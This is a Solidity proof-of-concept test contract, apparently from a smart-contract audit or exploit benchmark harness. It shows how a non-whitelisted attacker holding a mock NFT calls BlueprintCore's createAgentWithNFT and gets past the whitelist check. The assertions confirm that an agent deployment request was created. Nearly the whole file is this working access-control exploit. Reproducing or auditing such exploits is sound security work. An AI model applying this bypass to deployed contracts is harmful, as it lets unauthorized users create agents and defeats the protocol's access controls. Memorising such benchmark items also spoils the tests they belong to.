// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_485_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("admin_action", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        // Deploy mock NFT and mint tokenId 1 to attacker
        MockERC721 nft = new MockERC721();
        nft.mint(attacker, 1);

        // Admin sets the NFT contract address
        blueprint.setNFTContractAddress(address(nft));

        // Ensure attacker is not whitelisted
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");

        // Prepare calldata for createAgentWithNFT with a fresh projectId
        bytes32 freshProjectId = keccak256("attackerProject");
        string memory base64Proposal = "proposal";
        address privateWorker = address(0);
        string memory serverURL = "https://example.com";
        uint256 tokenId = 1;

        bytes memory data = abi.encodeWithSelector(
            BlueprintCore.createAgentWithNFT.selector,
            freshProjectId,
            base64Proposal,
            privateWorker,
            serverURL,
            tokenId
        );

        // Perform the bypass as the non-whitelisted attacker
        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Assert the forbidden effect: attacker created an agent despite not being whitelisted
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should still not be whitelisted");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "agent not created"
        );
    }
}
